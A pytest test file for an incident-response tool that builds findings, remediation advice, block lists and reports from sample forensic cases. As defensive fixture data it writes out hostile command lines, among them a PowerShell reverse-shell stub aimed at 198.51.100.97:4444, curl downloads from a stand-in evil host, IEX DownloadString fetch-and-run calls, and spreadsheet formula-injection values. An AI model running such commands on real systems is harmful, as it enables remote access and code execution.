"""The findings register, the advice, the block list, the readout and the report (v3.1)."""

import csv
import io
import json
import re
import shutil
import zipfile

import pytest
from fastapi.testclient import TestClient
from test_afa import _pkg, _rehash_manifest
from test_engagement import pdf_text
from typer.testing import CliRunner

from afa import blocklist, casebook, casereport
from afa import engagement as eng
from afa.advice import AFTER, BEFORE, TOGETHER, advise
from afa.case_tools import case_dispatch
from afa.cli import app
from afa.correlate import open_case
from afa.document import to_pdf, to_text
from afa.providers import CaseOfflinePlanner

CASE = "examples/sample-case"
run = lambda *a: CliRunner().invoke(app, ["engage", *map(str, a)])


@pytest.fixture(scope="module")
def sample():
    from afa import esxi
    return open_case(CASE, esxi=esxi.load(["examples/sample-esxi"]))


@pytest.fixture
def folder(tmp_path):
    eng.start(tmp_path / "e", "IR-2026-045", "Example Corp")
    return tmp_path / "e"


def ev(eid, ts="2026-05-02T10:00:00Z", **kw):
    return {"ts": ts, "event_id": eid, "channel": "Security", "computer": "APP-1", "user": "", "process": "", "parent_process": "", "cmdline": "", "dst_ip": "", "detail": "", **kw}


def one_host(tmp_path, **files):
    _pkg(tmp_path / "p" / "app-1", "APP-1", {f"{k}.json": v for k, v in files.items()})
    return open_case(str(tmp_path / "p"))


def of(reg, kind):
    return [f for f in reg["items"] if f["kind"] == kind]


def by_technique(reg, tid):
    return [f for f in reg["items"] if tid in f["techniques"]]


class TestFindings:
    def test_everything_the_analysis_mapped_is_in_it_once(self, sample):
        reg = casebook.register_of(sample)
        for t in sample.campaign["attack"]["techniques"]:
            rows = [f for f in reg["items"] if t["id"] in [*f["techniques"], f.get("about")]]
            assert rows and {h for f in rows for h in f["hosts"]} >= set(t["hosts"]), t["id"]
            assert all(len([h for h in f["hosts"]]) == 1 or f["kind"] == "hop" for f in rows)
        assert len({f["id"] for f in reg["items"]}) == reg["count"]
        assert [f["dest"] for f in of(reg, "hop")] == ["DB-02", "DC-01"]

    def test_each_has_a_record_a_confidence_and_a_plain_sentence(self, sample):
        for f in casebook.find_all(sample):
            assert f["evidence"] and f["confidence"] in ("high", "medium", "low") and f["because"] and f["plain"]
            if f["level"] == "lead":
                assert f["confidence"] == "low" and f["needs"] and not f["techniques"], f["id"]

    def test_every_technique_a_rule_can_raise_has_plain_words(self):
        from afa.lateral import TECHNIQUES
        from afa.tools import ATTACK_RULES
        known = {r["id"] for r in ATTACK_RULES} | set(TECHNIQUES)
        assert not {t for t in known if t not in casebook.PLAIN and t.split(".")[0] != "T1218"}

    def test_the_same_case_gives_the_same_register(self, sample):
        assert casebook.find_all(sample) == casebook.find_all(open_case(CASE, esxi=__import__("afa.esxi", fromlist=["load"]).load(["examples/sample-esxi"])))

    def test_a_quiet_host_has_no_finding_and_is_not_called_clean(self, tmp_path):
        case = one_host(tmp_path, events=[ev(4624, user="admin", detail="ok")])
        reg = casebook.register_of(case)
        assert reg["count"] == 0 and not advise(case, reg)["steps"]
        assert "does not prove" in " ".join(casereport.summary(case, reg)) and "does not prove" in " ".join(advise(case, reg)["notes"])
        b = blocklist.build(case, reg)
        assert not b["block"] and not b["hold"]

    def test_two_of_one_kind_on_one_record_are_both_kept(self, sample, monkeypatch):
        from afa.findings import item
        monkeypatch.setattr(casebook, "encryption_activity", lambda e: {"items": [item("encryption", "T1486", "lead", "", s, ["same row"], needs=["x"]) for s in ("a", "b", "a")]})
        rows = [f for f in casebook.find_all(sample) if f["kind"] == "encryption" and f["hosts"] == ["DB-02"]]
        assert sorted(f["statement"] for f in rows) == ["a", "b"] and len({f["id"] for f in rows}) == 2


class TestCalibration:
    """What is ordinary must not turn into a step, a block or a break-in."""

    def _new_account(self, tmp_path, **kw):
        return one_host(tmp_path, events=[ev(4720, user="new.employee", detail="A user account was created: new.employee", **kw)])

    def test_a_new_employee_is_no_break_in(self, tmp_path):
        case = self._new_account(tmp_path)
        reg = casebook.register_of(case)
        a = advise(case, reg)
        assert [f["level"] for f in reg["items"]] == ["lead"] and not a["steps"]
        text = to_text(casereport.readout_blocks(case, reg, a))
        assert "do not establish a break-in" in text and "How it began" not in text and "no reason to contain anything" in text

    def test_only_accounts_made_after_it_began_belong_to_it(self, tmp_path):
        shutil.copytree(CASE, tmp_path / "c")
        d = tmp_path / "c" / "dc-01"
        rows = json.loads((d / "events.json").read_text(encoding="utf-8-sig"))
        old = next(r for r in rows if r["event_id"] == 4720)
        (d / "events.json").write_text(json.dumps([*rows, {**old, "ts": "2026-04-20T09:00:00Z", "user": "new.employee", "detail": "A user account was created: new.employee"}]))
        _rehash_manifest(d)
        case = open_case(str(tmp_path / "c"))
        reg = casebook.register_of(case)
        rows = {tuple(f["accounts"]): f["level"] for f in of(reg, "account") if f["hosts"] == ["DC-01"]}
        assert rows == {("svc_backup2",): "finding", ("new.employee",): "lead"}
        assert not any("new.employee" in s["do"] for s in advise(case, reg)["steps"]) and any("svc_backup2" in s["do"] and s["do"].startswith("Disable") for s in advise(case, reg)["steps"])
        assert casereport._key(reg)[0]["kind"] == "entry"

    def test_one_odd_service_on_a_quiet_fleet(self):
        case = open_case("examples/sample-fleet")
        reg = casebook.register_of(case)
        a = advise(case, reg)
        text = " ".join(casereport.summary(case, reg))
        assert "do not establish a break-in" in text and "APP-15" in text and not a["steps"] and a["check_first"]

    def test_a_machine_that_is_only_possible_gives_leads(self, tmp_path):
        p = "C:\\Users\\u\\AppData\\Local\\Temp\\VendorUpdate.exe"
        case = one_host(tmp_path, processes=[{"pid": 5, "ppid": 1, "name": "VendorUpdate.exe", "path": p, "cmdline": p, "user": "u", "created": "2026-05-02T10:00:00Z", "hash": "11" * 20}],
                        network=[{"process": "VendorUpdate.exe", "pid": 5, "local": "192.0.2.5:5000", "remote": "198.51.100.7:443", "state": "Established"}])
        reg = casebook.register_of(case)
        assert reg["count"] and reg["findings"] == 0 and not advise(case, reg)["steps"] and not blocklist.build(case, reg)["block"]
        assert not any("attacker" in f["plain"] for f in reg["items"])


    @pytest.mark.parametrize("name,level", [("C:\\Users\\u\\AppData\\Local\\Temp\\VendorUpdate.exe", "lead"), ("C:\\Users\\Public\\svchost.exe", "finding")])
    def test_an_administrators_logon_counts_only_from_a_machine_that_was_hit(self, tmp_path, name, level):
        base = name.split("\\")[-1]
        _pkg(tmp_path / "p" / "ws1", "WS1", {"processes.json": [{"pid": 5, "ppid": 1, "name": base, "path": name, "cmdline": name, "user": "u", "created": "2026-05-02T10:00:00Z", "hash": ""}],
             "network.json": [{"process": base, "pid": 5, "local": "192.0.2.5:5000", "remote": "198.51.100.7:443", "state": "Established"}]})
        _pkg(tmp_path / "p" / "dc1", "DC1", {"events.json": [ev(4624, ts="2026-05-02T11:00:00Z", computer="DC1", user="CORP\\admin", logon_type="10", src_ip="192.0.2.5", src_host="WS1", detail="logon")]})
        m = json.loads((tmp_path / "p" / "dc1" / "manifest.json").read_text())
        m["host"]["domain_role"] = 5
        (tmp_path / "p" / "dc1" / "manifest.json").write_text(json.dumps(m))
        case = open_case(str(tmp_path / "p"))
        reg = casebook.register_of(case)
        a = advise(case, reg)
        assert [f["level"] for f in of(reg, "hop")] == [level]
        assert any("krbtgt" in s["do"] for s in a["steps"]) == bool(a["steps"]) == (level == "finding")
        assert ("do not establish a break-in" in " ".join(casereport.summary(case, reg))) == (level == "lead")
        if level == "finding":                      # a reviewer explains everything on the first machine: the logon is a question again
            eng.start(tmp_path / "e", "IR-TEST-02")
            for f in reg["items"]:
                if f["hosts"] == ["WS1"]:
                    casebook.review(tmp_path / "e", reg["items"], f["id"], "dismissed", "T", "our own test")
            reg = casebook.register_of(case, tmp_path / "e")
            assert [f["level"] for f in of(reg, "hop")] == ["lead"] and not advise(case, reg)["steps"]

    def test_a_program_in_the_public_folder_is_not_blocked_for_that(self, tmp_path):
        p = "C:\\Users\\Public\\Zoom\\Zoom.exe"
        case = one_host(tmp_path, processes=[{"pid": 5, "ppid": 1, "name": "Zoom.exe", "path": p, "cmdline": p, "user": "u", "created": "2026-05-02T10:00:00Z", "hash": "11" * 20}],
                        network=[{"process": "Zoom.exe", "pid": 5, "local": "192.0.2.5:5000", "remote": "198.51.100.7:443", "state": "Established"}])
        b = blocklist.build(case, casebook.register_of(case))
        assert not b["block"] and {"198.51.100.7", "11" * 20} <= {x["value"] for x in b["hold"]}

    def test_machines_that_must_not_be_touched_are_in_no_step(self, sample, folder):
        eng.answer(folder, {"exclude": "db-02,192.0.2.13"})
        off = eng.kept_off(eng.scope(folder), sample.campaign)
        assert off == {"DB-02": "yes", "DC-01": "yes"}
        a = advise(sample, casebook.register_of(sample), off)
        for s in a["steps"]:
            if "Isolate these hosts" in s["do"] or s["do"].startswith("Reimage"):
                assert s["do"].endswith(": WEB-01") and "DB-02, DC-01 shows the same" in s["care"]
            if s["do"].startswith("Remove the attacker's persistence"):
                assert s["hosts"] == ["WEB-01"]
            assert "promote a new domain controller" not in s["care"]
        assert "must never be touched" in a["notes"][0]

    def test_an_exclusion_for_another_domain_keeps_nobody_out(self, sample, folder):
        eng.answer(folder, {"exclude": "*.ot.corp.example"})
        assert eng.kept_off(eng.scope(folder), sample.campaign) == {}
        eng.answer(folder, {"exclude": "*.corp.example"})
        assert set(eng.kept_off(eng.scope(folder), sample.campaign).values()) == {"yes"}
        a = advise(sample, casebook.register_of(sample), {"DB-02": "unsure"})
        assert "cannot be told here" in a["notes"][0] and not any("You said that" in n for n in a["notes"])


class TestManyRecords:
    def test_every_host_keeps_its_own_records_and_none_is_cut_in_silence(self, tmp_path):
        for n in range(8):
            evil = "C:\\Users\\Public\\svchost.exe"
            _pkg(tmp_path / "p" / f"h{n}", f"H{n}", {"processes.json": [{"pid": 5, "ppid": 1, "name": "svchost.exe", "path": evil, "cmdline": evil, "user": "u", "created": "2026-05-02T10:00:00Z", "hash": ""}],
                 "network.json": [{"process": "svchost.exe", "pid": 5, "local": f"192.0.2.{n + 1}:5000", "remote": f"203.0.113.{n + 1}:443", "state": "Established"}],
                 "events.json": [ev(7045, channel="System", computer=f"H{n}", ts=f"2026-05-02T10:00:{i:02d}Z", cmdline=evil, process="svchost.exe", service_name=f"s{i}", detail=f"A new service was installed: s{i}n{n} ({evil})") for i in range(20)]})
        case = open_case(str(tmp_path / "p"))
        reg = casebook.register_of(case)
        assert {x["value"] for x in blocklist.build(case, reg)["block"] if x["type"] == "ipv4"} == {f"203.0.113.{n + 1}" for n in range(8)}
        services = [f for f in reg["items"] if "T1543.003" in f["techniques"]]
        assert [f["hosts"] for f in services] and len(services) == 8 and all(f["records"] >= 20 for f in services)
        text = to_text(casereport.report_blocks(case, reg, advise(case, reg), blocklist.build(case, reg))[0])
        assert "more record(s) belong to it" in text and "more: afa engage findings --show" in text

    def test_a_new_record_makes_a_review_old(self, tmp_path):
        def build(n):
            shutil.rmtree(tmp_path / "p", ignore_errors=True)
            return one_host(tmp_path, events=[ev(7045, channel="System", ts=f"2026-05-02T10:00:{i:02d}Z", cmdline=f"C:\\Windows\\Temp\\v{i}.exe", process=f"v{i}.exe", service_name=f"s{i}", detail=f"A new service was installed: s{i} (C:\\Windows\\Temp\\v{i}.exe)") for i in range(n)])
        eng.start(tmp_path / "e", "IR-TEST-02")
        items = casebook.find_all(build(7))
        f = next(x for x in items if "T1543.003" in x["techniques"])
        casebook.review(tmp_path / "e", items, f["id"], "dismissed", "T", "the vendor's")
        again = lambda n: next(x for x in casebook.register_of(build(n), tmp_path / "e")["items"] if x["id"] == f["id"])
        assert again(7)["set_aside"] and again(8)["stale"] and not again(8)["set_aside"]

    def test_the_names_of_the_folders_do_not_matter(self, tmp_path):
        for a, b in zip(("web-01", "db-02", "dc-01"), ("a", "z", "m")):
            shutil.copytree(f"{CASE}/{a}", tmp_path / "c" / b)
        digests = lambda c: sorted((f["id"], f["digest"]) for f in casebook.find_all(c))
        assert digests(open_case(str(tmp_path / "c"))) == digests(open_case(CASE))


class TestReviews:
    def test_a_review_never_changes_the_finding(self, sample, folder):
        lead = of(casebook.register_of(sample), "attempt")[0]
        casebook.review(folder, casebook.find_all(sample), lead["id"].lower(), "confirmed", "T. Example", "the customer said nobody did this")
        now = next(f for f in casebook.register_of(sample, folder)["items"] if f["id"] == lead["id"])
        assert now["level"] == "lead" and now["confidence"] == "low" and not now["techniques"] and now["digest"] == lead["digest"] and now["status"] == "true positive by T. Example"

    def test_a_name_and_a_reason_are_needed(self, sample, folder):
        items = casebook.find_all(sample)
        lead, finding = of({"items": items}, "attempt")[0]["id"], of({"items": items}, "entry")[0]["id"]
        for args in ((finding, "dismissed", "T"), (lead, "confirmed", "T"), (finding, "confirmed", " "), (finding, "maybe", "T"), ("F-0", "confirmed", "T"), (finding, "open", "T")):
            with pytest.raises(ValueError):
                casebook.review(folder, items, *args)
        assert not (folder / "reviews.jsonl").exists()

    def test_set_aside_gives_no_advice_and_stays_in_the_report(self, sample, folder):
        items = casebook.find_all(sample)
        for f in items:
            if f["kind"] in ("transfer", "dcsync"):
                casebook.review(folder, items, f["id"], "dismissed", "T. Example", "our own test")
        reg = casebook.register_of(sample, folder)
        a = advise(sample, reg)
        assert reg["set_aside"] == 2 and not any("legal" in s["do"] for s in a["steps"])
        # the domain controller was still hit, so its passwords count as known. The step says that no record shows them taken
        assert "No record shows that they were taken" in next(s for s in a["steps"] if "krbtgt" in s["do"])["why"]
        assert not any("Command to send" in s for s in casereport.summary(sample, reg))
        text = to_text(casereport.report_blocks(sample, reg, a, blocklist.build(sample, reg), folder)[0])
        assert "False positives, set aside after a review" in text and "our own test" in text
        assert "203.0.113.77" in [x["value"] for x in blocklist.build(sample, reg)["hold"]]

    def test_a_review_of_an_older_version_says_so_and_does_not_set_aside(self, sample, folder):
        items = casebook.find_all(sample)
        f = of({"items": items}, "encryption")[0]
        casebook.review(folder, [{**f, "digest": "older"}], f["id"], "dismissed", "T", "x")
        now = next(x for x in casebook.register_of(sample, folder)["items"] if x["id"] == f["id"])
        assert now["stale"] and not now["set_aside"] and "older version" in now["status"]

    def test_a_reviewed_finding_that_is_gone_is_named(self, sample, folder):
        casebook.review(folder, [{"id": "F-GONE", "level": "finding", "digest": "x", "statement": "it was here"}], "F-GONE", "confirmed", "T")
        reg = casebook.register_of(sample, folder)
        assert reg["gone"][0]["statement"] == "it was here"

    def test_a_changed_list_makes_the_report_a_draft(self, sample, folder):
        items = casebook.find_all(sample)
        with pytest.raises(ValueError):
            casebook.sign_off(folder, sample, "T")
        for f in items:
            casebook.review(folder, items, f["id"], "confirmed", "T", "seen")
        assert "nobody has signed" in casereport.draft(casebook.register_of(sample, folder), [])
        casebook.sign_off(folder, sample, "T. Lead")
        items2 = casebook.register_of(sample, folder)["items"]
        casebook.review(folder, items2, of({"items": items2}, "transfer")[0]["id"], "dismissed", "M", "x")
        assert not casebook.register_of(sample, folder)["signed"], "a decision that came later is not what was signed"
        casebook.review(folder, items2, of({"items": items2}, "transfer")[0]["id"], "confirmed", "T", "x")
        casebook.sign_off(folder, sample, "T. Lead")
        assert casebook.register_of(sample, folder)["signed"] and not casebook.register_of(open_case(CASE), folder)["signed"], "without the ESXi logs it is another case"
        reg = casebook.register_of(sample, folder)
        blocks = lambda r: casereport.report_blocks(sample, r, advise(sample, r), blocklist.build(sample, r), folder)
        assert reg["to_review"] == 0 and blocks(reg)[1] == "" and "Signed off by T. Lead" in to_text(blocks(reg)[0])
        p = folder / "reviews.jsonl"
        p.write_text(p.read_text().replace('"by": "T"', '"by": "X"', 1))
        reg = casebook.register_of(sample, folder)
        assert reg["problems"] and blocks(reg)[1].startswith("DRAFT") and not reg["signed"]
        with pytest.raises(ValueError):
            casebook.review(folder, items, items[0]["id"], "confirmed", "T", "x")


class TestAdvice:
    def test_every_step_rests_on_a_finding_and_never_on_a_lead(self, sample):
        reg = casebook.register_of(sample)
        level = {f["id"]: f["level"] for f in reg["items"]}
        a = advise(sample, reg)
        assert a["steps"] and all(s["findings"] and all(level[i] == "finding" for i in s["findings"]) for s in a["steps"])
        assert {x["id"] for x in a["check_first"]} == {i for i, v in level.items() if v == "lead"}

    def test_the_order_and_the_cautions(self, sample):
        a = advise(sample, casebook.register_of(sample))["steps"]
        order = [TOGETHER, AFTER, BEFORE]
        assert [order.index(s["when"]) for s in a] == sorted(order.index(s["when"]) for s in a) and [s["n"] for s in a] == list(range(1, len(a) + 1))
        off = next(s for s in a if "Isolate these hosts" in s["do"])
        assert "leave them powered on" in off["do"] and "DC-01 is a domain controller" in off["care"] and "esx-01" not in off["do"]
        krb = next(s for s in a if "krbtgt" in s["do"])
        assert "10 hours" in krb["care"] and krb["source"].startswith("https://learn.microsoft.com/")
        locked = next(s for s in a if s["do"].startswith("Disable these accounts"))["do"]
        assert all(x in locked for x in ("svc_backup", "svc_backup2", "jdoe"))
        assert "svc_sql" in next(s for s in a if "of these service accounts" in s["do"])["do"]

    def test_a_lead_alone_gives_a_question_and_no_step(self, tmp_path):
        case = one_host(tmp_path, events=[ev(4728, user="", detail="added", group_name="Domain Admins", group_sid="S-1-5-21-1-2-3-512", member="CORP\\new", subject_user="boss")])
        reg = casebook.register_of(case)
        a = advise(case, reg)
        assert not a["steps"] and (reg["leads"] == len(a["check_first"]))


class TestBlocklist:
    def test_the_sample_case(self, sample):
        b = blocklist.build(sample, casebook.register_of(sample))
        assert {x["value"] for x in b["block"]} == {"203.0.113.45", "203.0.113.77", "A94A8FE5CCB19BA61C4C0873D391E987982FBBD3", "DF5776BE552DCDE8B6FDD18D5624730298AF4C72F456521E2FE2EBC9DFCDA43C", "http://cdn.example-update.test/a", "http://cdn.example-update.test/svchost.exe", "updates.example-c2.test"}
        names = {x["value"].split("\\")[-1] for x in b["search"]}
        assert {"version.dll", "evil.sys", "svcsync.exe", "f.exe", "deploy.ps1"} <= names and "ordinary uses" in b["hold"][0]["held"][0]
        assert all(x["findings"] for x in b["block"]) and {x["type"] for x in b["search"]} == {"path", "account"}

    def _hold(self, sample, monkeypatch, value, kind=None, **kw):
        """What happens to one more indicator that the analysis would give."""
        monkeypatch.setattr(blocklist, "seed_indicators", lambda *a: [{"value": value, "type": kind or blocklist.classify(value), "origins": ["test"]}])
        b = blocklist.build(sample, kw.pop("reg", None) or casebook.register_of(sample), **kw)
        first = next(x for x in b["block"] + b["hold"] + b["search"] if x["value"] == value)
        return "; ".join(first.get("held", [])) if first in b["hold"] else "BLOCK" if first in b["block"] else "search"

    @pytest.mark.parametrize("value,why", [
        ("10.1.2.3", "not an address on the internet"), ("172.20.0.1", "not an address on the internet"), ("100.64.1.1", "not an address on the internet"), ("::1", "not an address on the internet"), ("fe80::1", "not an address on the internet"),
        ("192.0.2.200", "same network"), ("8.8.8.8", "public name server"), ("198.51.100.9", "no finding names it"),
        ("https://raw.githubusercontent.com/a/b.ps1", "githubusercontent.com is a service that many share"), ("https://drop.box.com.evil.test/x", "no finding names it"), ("http://files.corp.example/a.exe", "customer's own domain"),
        ("da39a3ee5e6b4b0d3255bfef95601890afd80709", "empty file"), ("2ba5c84e15873251c1b6b52ba7e3316434e144a0", "ordinary uses"), ("e5222a8b2f4f1b28bd84034579630e80fa10f2ee", "ordinary uses"), ("http://a b/", "form that a block list can take"), ("http://[x/", "form that a block list can take")])
    def test_what_is_held_and_why(self, sample, monkeypatch, value, why):
        assert why in self._hold(sample, monkeypatch, value, "url" if value.startswith("http") else None)

    def test_sites_that_every_program_asks_for_and_scripts_of_administrators(self, tmp_path):
        shutil.copytree(CASE, tmp_path / "c")
        w, d = tmp_path / "c" / "web-01", tmp_path / "c" / "db-02"
        rows = json.loads((w / "sysmon.json").read_text(encoding="utf-8-sig"))
        q = next(r for r in rows if r["event_id"] == 22)
        more = [{**q, "image": i, "query_name": n, "query_results": "", "detail": f"DNS query: {n} by {i}"} for i, n in (("C:\\Windows\\Temp\\VendorSetup.exe", "downloads.vendor-example.com"), ("C:\\Users\\Public\\svchost.exe", "ocsp.digicert.com"))]
        ran = {**next(r for r in rows if r["event_id"] == 1), "image": "C:\\Windows\\Temp\\VendorSetup.exe", "command_line": "C:\\Windows\\Temp\\VendorSetup.exe /S", "original_file_name": "", "hashes": "", "sha256": "", "detail": "Process created: C:\\Windows\\Temp\\VendorSetup.exe"}
        (w / "sysmon.json").write_text(json.dumps([*rows, ran, *more]))
        rows = json.loads((d / "events.json").read_text(encoding="utf-8-sig"))
        urls = ["http://10.0.0.5/wsus/fix.ps1", "http://fileserver/fix.ps1", "https://aka.ms/install-powershell.ps1", "https://tools.vendor-example.com/install.ps1"]
        (d / "events.json").write_text(json.dumps([*rows, *[ev(4104, channel="Microsoft-Windows-PowerShell/Operational", computer="DB-02", process="powershell.exe", detail=f"ScriptBlock: IEX (New-Object Net.WebClient).DownloadString('{u}')", cmdline=f"IEX (New-Object Net.WebClient).DownloadString('{u}')") for u in urls]]))
        _rehash_manifest(w)
        _rehash_manifest(d)
        case = open_case(str(tmp_path / "c"))
        b = blocklist.build(case, casebook.register_of(case))
        held = {x["value"]: "; ".join(x["held"]) for x in b["hold"]}
        assert not {x["value"] for x in b["block"]} & {*urls, "downloads.vendor-example.com", "ocsp.digicert.com"} and set(urls) <= set(held)
        assert "its folder" in held["downloads.vendor-example.com"] and "digicert.com" in held["ocsp.digicert.com"] and "Administrators fetch scripts" in held[urls[3]]
        assert "http://cdn.example-update.test/a" in {x["value"] for x in b["block"]}

    def test_whatever_a_finding_names_is_in_one_of_the_lists(self, tmp_path):
        shutil.copytree(CASE, tmp_path / "c")
        d = tmp_path / "c" / "web-01"
        rows = json.loads((d / "events.json").read_text(encoding="utf-8-sig"))
        more = [("powershell.exe", "powershell -nop -w hidden -c \"$c=New-Object Net.Sockets.TCPClient('198.51.100.97',4444)\""), ("curl.exe", "curl.exe -o C:\\Users\\Public\\p.dat files.evil-host.test/p.dat")]
        (d / "events.json").write_text(json.dumps([*rows, *[ev(4688, computer="WEB-01", process=p, cmdline=c, detail=c) for p, c in more]]))
        _rehash_manifest(d)
        case = open_case(str(tmp_path / "c"))
        b = blocklist.build(case, casebook.register_of(case))
        assert {"198.51.100.97", "files.evil-host.test"} <= {x["value"] for x in b["hold"]} and "C:\\Users\\Public\\p.dat" in {x["value"] for x in b["search"]}

    def test_an_address_is_matched_whole(self, sample, monkeypatch):
        assert "no finding" in self._hold(sample, monkeypatch, "203.0.113.4") and self._hold(sample, monkeypatch, "203.0.113.45") == "BLOCK"

    def test_the_operators_own_list_wins(self, sample, monkeypatch, tmp_path):
        good = tmp_path / "good.txt"
        good.write_text("203.0.113.45  # our partner\n")
        assert "known good" in self._hold(sample, monkeypatch, "203.0.113.45", known_good=good)
        good.write_text("203.0.113.0/24\nexample-update.test\n")
        assert "known good" in self._hold(sample, monkeypatch, "203.0.113.45", known_good=good) and "known good" in self._hold(sample, monkeypatch, "http://cdn.example-update.test/a", "url", known_good=good)

    def test_an_installer_in_a_temporary_folder_is_never_blocked(self, tmp_path):
        """The twin of the attacker's file: same folder, on a machine that really was hit by something else."""
        path, sha = "C:\\Windows\\Temp\\vendor-setup.exe", "11" * 20
        evil, bad = "C:\\Users\\Public\\svchost.exe", "22" * 20
        case = one_host(tmp_path, processes=[{"pid": 5, "ppid": 1, "name": p.split("\\")[-1], "path": p, "cmdline": p, "user": "u", "created": "2026-05-02T10:00:00Z", "hash": h} for p, h in ((path, sha), (evil, bad))],
                        network=[{"process": p, "pid": 5, "local": "192.0.2.5:5000", "remote": r, "state": "Established"} for p, r in (("vendor-setup.exe", "198.51.100.7:443"), ("svchost.exe", "203.0.113.9:443"))],
                        events=[ev(7045, channel="System", cmdline=evil, process="svchost.exe", service_name="x", detail=f"A new service was installed: x ({evil})")])
        b = blocklist.build(case, casebook.register_of(case))
        held = {x["value"]: "; ".join(x["held"]) for x in b["hold"]}
        assert {"203.0.113.9", bad} <= {x["value"] for x in b["block"]}
        assert "nothing but its folder" in held[sha] and "only thing against the program" in held["198.51.100.7"]

    def test_a_formula_never_reaches_a_spreadsheet(self, sample, tmp_path):
        r = {"block": [], "hold": [], "search": [{"value": v, "type": "path", "origins": [], "findings": []} for v in ("=HYPERLINK(\"http://x\")", "+1", "@x", "-1", "a\n=1", "\t=1")]}
        blocklist.write(tmp_path, r)
        rows = list(csv.reader(io.StringIO((tmp_path / "search.csv").read_text(encoding="utf-8-sig"))))[1:]
        assert len(rows) == 6 and not any(c[:1] in ("=", "+", "-", "@") for row in rows for c in row)

    def test_an_older_list_does_not_stay(self, sample, tmp_path):
        blocklist.write(tmp_path, blocklist.build(sample, casebook.register_of(sample)))
        assert "203.0.113.45" in (tmp_path / "block-addresses.txt").read_text()
        blocklist.write(tmp_path, {"block": [], "hold": [], "search": []})
        assert (tmp_path / "block-addresses.txt").read_text() == ""


class TestReport:
    def _all(self, sample, folder, **kw):
        reg = casebook.register_of(sample, folder)
        return casereport.report_blocks(sample, reg, advise(sample, reg), blocklist.build(sample, reg), folder, eng.requests(folder), eng.scope(folder), **kw)

    def test_it_holds_every_finding_with_its_records_and_the_method(self, sample, folder, tmp_path):
        (tmp_path / "vpn.log").write_text("x")
        eng.request(folder, "VPN logs")
        eng.receive(folder, "R-01", [tmp_path / "vpn.log"], "J. Admin")
        blocks, banner = self._all(sample, folder)
        text = to_text(blocks)
        for f in casebook.find_all(sample):
            assert f["id"] in text and f["evidence"][0].replace("\n", " ")[:60] in text.replace("\n    ", " ")
        assert banner.startswith("DRAFT") and "No language model" in text and "EventRecordID=51213" in text and "vpn.log" in text and eng.read(folder / "evidence-register.jsonl")[0]["sha256"] in text
        assert [b[1][0] for b in blocks if b[0] == "h1"] == [str(i) for i in range(1, 10)]
        assert pdf_text(to_pdf(blocks, "t", banner)).count("DRAFT") >= 10

    def test_a_file_that_changed_after_it_arrived(self, sample, folder, tmp_path):
        f = tmp_path / "vpn.log"
        f.write_text("x")
        eng.request(folder, "VPN logs")
        eng.receive(folder, "R-01", [f])
        assert "hashed again" in to_text(self._all(sample, folder, rehash=True)[0])
        f.write_text("y")
        blocks, banner = self._all(sample, folder, rehash=True)
        assert "failed" in banner and "changed after it arrived" in to_text(blocks)
        f.unlink()
        blocks, banner = self._all(sample, folder, rehash=True)
        assert "failed" in banner and "not in its place" in to_text(blocks)

    def test_the_readout_is_short_plain_and_says_what_is_open(self, sample, folder):
        eng.answer(folder, {"cloud": "yes"})
        eng.request(folder, "The firewall's traffic logs")
        eng.set_request(folder, "R-01", "unavailable", note="never kept")
        reg = casebook.register_of(sample, folder)
        blocks = casereport.readout_blocks(sample, reg, advise(sample, reg), eng.requests(folder), eng.scope(folder), "America/Chicago")
        text = to_text(blocks)
        assert "2026-05-02 04:10" in text and "never kept" in text and "cloud directory" in text and "not know yet" in text
        assert len(text) < 8000 and not re.search(r"T1\d{3}|C:\\|event \d{4}", text)
        assert not any(f["statement"] in text for f in reg["items"] if f["level"] == "lead")

    def test_no_dash_marks_in_our_own_sentences(self, sample, folder):
        reg = casebook.register_of(sample, folder)
        for part in (json.dumps(advise(sample, reg), ensure_ascii=False).split('"details"')[0], to_text(casereport.readout_blocks(sample, reg, advise(sample, reg)))):
            assert not re.search("[\u2013\u2014]", part)

    def test_a_wrong_zone_is_refused(self, sample):
        reg = casebook.register_of(sample)
        with pytest.raises(ValueError):
            casereport.readout_blocks(sample, reg, advise(sample, reg), zone="Middle/Earth")


class TestCliAndConsole:
    def test_from_the_packages_to_the_report(self, folder):
        assert "afa engage use" in run("findings", folder).output
        assert run("use", folder, "--packages", folder / "nothing").exit_code == 1 and not (folder / "sources.json").exists()
        assert run("use", folder, "--packages", CASE, "--esxi", "examples/sample-esxi").exit_code == 0
        r = run("findings", folder, "--out", folder / "f.json")
        assert r.exit_code == 0 and "44 finding(s)" in r.output
        fid = next(f["id"] for f in json.loads((folder / "f.json").read_text())["items"] if f["kind"] == "encryption")
        assert run("review", folder, fid, "confirmed", "--by", "T. Example").exit_code == 0
        assert "true positive by T. Example" in run("findings", folder, "--show", fid).output
        assert run("findings", folder, "--show", "F-NONE").exit_code == 1
        assert "krbtgt" in run("advice", folder).output
        assert run("blocklist", folder).exit_code == 0 and (folder / "block-list" / "block-hashes.txt").read_text().strip()
        for name in ("readout", "report"):
            r = run(name, folder, "--zone", "America/Chicago")
            assert r.exit_code == 0, r.output
            assert (folder / f"{name}.pdf").read_bytes().startswith(b"%PDF") and zipfile.ZipFile(folder / f"{name}.docx").testzip() is None

    def test_the_readout_is_a_draft_when_the_report_is(self, folder):
        run("use", folder, "--packages", CASE)
        eng.request(folder, "VPN logs")
        items = casebook.find_all(open_case(CASE))
        for f in items:
            casebook.review(folder, items, f["id"], "confirmed", "T", "seen")
        assert run("sign-off", folder, "--by", "T").exit_code == 0
        run("readout", folder)
        assert "DRAFT" not in pdf_text((folder / "readout.pdf").read_bytes())
        (folder / "requests.jsonl").write_text((folder / "requests.jsonl").read_text().replace("VPN", "vpn"))
        run("readout", folder)
        assert "DRAFT" in pdf_text((folder / "readout.pdf").read_bytes())

    def test_a_list_from_windows_and_one_that_is_no_text(self, folder):
        run("use", folder, "--packages", CASE)
        (folder / "x.bin").write_bytes(b"\x80\x81\xff")
        assert run("blocklist", folder, "--known-good", folder / "x.bin").exit_code == 1 and not (folder / "known-good.txt").exists()
        (folder / "g.txt").write_bytes("203.0.113.45\r\n".encode("utf-16"))
        assert run("blocklist", folder, "--known-good", folder / "g.txt").exit_code == 0
        assert "203.0.113.45" not in (folder / "block-list" / "block-addresses.txt").read_text() and run("report", folder).exit_code == 0

    def test_a_new_known_good_list_ends_the_sign_off_at_once(self, folder):
        run("use", folder, "--packages", CASE)
        items = casebook.find_all(open_case(CASE))
        for f in items:
            casebook.review(folder, items, f["id"], "confirmed", "T", "seen")
        run("sign-off", folder, "--by", "T")
        assert "is signed off" in run("report", folder).output
        (folder / "g.txt").write_text("198.51.100.1\n")
